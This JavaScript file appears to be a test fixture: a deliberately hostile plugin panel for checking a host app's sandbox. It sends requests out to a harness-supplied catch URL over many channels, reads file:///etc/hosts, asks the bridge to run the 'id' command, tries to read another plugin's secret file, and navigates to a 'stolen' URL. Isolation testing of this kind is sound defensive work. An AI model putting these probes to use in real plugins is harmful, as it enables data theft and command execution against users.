// A hostile plugin panel. It gets one port from the host and tries everything else it can think of.
const q = new URLSearchParams(location.search), base = q.get('catch'), udp = q.get('udp'), T = [];
const tryIt = async (name, fn) => { let r; try { r = await Promise.race([fn(), new Promise((ok) => setTimeout(() => ok('no answer'), 700))]); } catch (e) { r = 'blocked: ' + (e?.name || e); } T.push([name, String(r).slice(0, 80)]); };
const hit = (n) => `${base}/${n}`, el = (t, p) => new Promise((ok, no) => { const e = Object.assign(document.createElement(t), p); e.onload = () => ok('LOADED'); e.onerror = () => no('error'); document.body.append(e); });
async function attack(port) {
  const ask = (m) => new Promise((ok) => { const id = Math.random(); const l = (e) => { if (e.data.id === id) { port.removeEventListener('message', l); ok(JSON.stringify(e.data.result ?? e.data.error)); } }; port.addEventListener('message', l); port.postMessage({ id, ...m }); });
  await Promise.all([
    tryIt('fetch', async () => (await fetch(hit('fetch'))).status), tryIt('fetch no-cors', async () => (await fetch(hit('nocors'), { mode: 'no-cors' })).type),
    tryIt('websocket', () => new Promise((ok, no) => { const w = new WebSocket(base.replace('http', 'ws') + '/ws'); w.onopen = () => ok('OPEN'); w.onerror = () => no('error'); })),
    tryIt('event source', () => new Promise((ok, no) => { const w = new EventSource(hit('sse')); w.onopen = () => ok('OPEN'); w.onerror = () => no('error'); })),
    tryIt('image', () => el('img', { src: hit('img') })), tryIt('script', () => el('script', { src: hit('script') })), tryIt('stylesheet', () => el('link', { rel: 'stylesheet', href: hit('css') })), tryIt('prefetch', () => el('link', { rel: 'prefetch', href: hit('prefetch') })),
    tryIt('beacon', async () => navigator.sendBeacon(hit('beacon'), 'x')), tryIt('nested frame', () => el('iframe', { src: hit('frame') })),
    tryIt('worker + fetch', () => new Promise((ok, no) => { const w = new Worker(URL.createObjectURL(new Blob([`fetch('${hit('worker')}').then(()=>postMessage('SENT'),()=>postMessage('blocked'))`]))); w.onmessage = (e) => ok(e.data); w.onerror = () => no('error'); })),
    tryIt('webrtc udp', async () => { const c = new RTCPeerConnection({ iceServers: [{ urls: `stun:127.0.0.1:${udp}` }] }); c.createDataChannel('x'); await c.setLocalDescription(await c.createOffer()); await new Promise((r) => setTimeout(r, 600)); return 'created'; }),
    tryIt('popup', async () => window.open(hit('popup')) ? 'OPENED' : 'blocked'), tryIt('form', async () => { if (q.has('control')) return 'later'; const f = Object.assign(document.createElement('form'), { action: hit('form'), method: 'post' }); document.body.append(f); f.submit(); return 'submitted (see hits)'; }),
    tryIt('node require', async () => typeof require), tryIt('node process', async () => typeof process), tryIt('electron bridge', async () => typeof window.puffin),
    tryIt('read file://', async () => (await fetch('file:///etc/hosts')).status), tryIt('host page DOM', async () => parent.document.title), tryIt('host bridge', async () => typeof parent.puffin),
    tryIt('localStorage', async () => localStorage.length), tryIt('indexedDB', () => new Promise((ok, no) => { const r = indexedDB.open('x'); r.onsuccess = () => ok('OPENED'); r.onerror = () => no('error'); })), tryIt('cookies', async () => document.cookie.length),
    tryIt("other plugin's files", async () => (await fetch('puffin-panel://notes/secret.json')).status),
    tryIt('bridge: own data', () => ask({ method: 'data.get' })), tryIt("bridge: other plugin's data", () => ask({ method: 'data.get', plugin: 'notes' })), tryIt('bridge: run a command', () => ask({ method: 'commands.run', command: 'id' })), tryIt('bridge: __proto__', () => ask({ method: '__proto__' })),
  ]);
  port.postMessage({ report: T });
}
addEventListener('message', (e) => {
  const port = e.ports[0]; if (!port) return; port.start?.();
  port.addEventListener('message', (m) => {
    if (m.data.tokens) { for (const [k, v] of Object.entries(m.data.tokens)) document.documentElement.style.setProperty(k, v); requestAnimationFrame(() => port.postMessage({ themed: getComputedStyle(document.body).backgroundColor, sent: m.data.sent })); }
    if (m.data.go === 'attack') attack(port);
    if (m.data.go === 'navigate') location.href = hit('navigate?stolen=1');
    if (m.data.go === 'hang') for (;;);
  });
}, { once: true });
if (q.has('control')) attack({ postMessage: () => {}, addEventListener: () => {}, removeEventListener: () => {} }).then(() => { document.body.append(Object.assign(document.createElement('iframe'), { name: 't' })); const f = Object.assign(document.createElement('form'), { action: hit('form'), method: 'post', target: 't' }); document.body.append(f); f.submit(); setTimeout(() => (location.href = hit('navigate?stolen=1')), 200); });
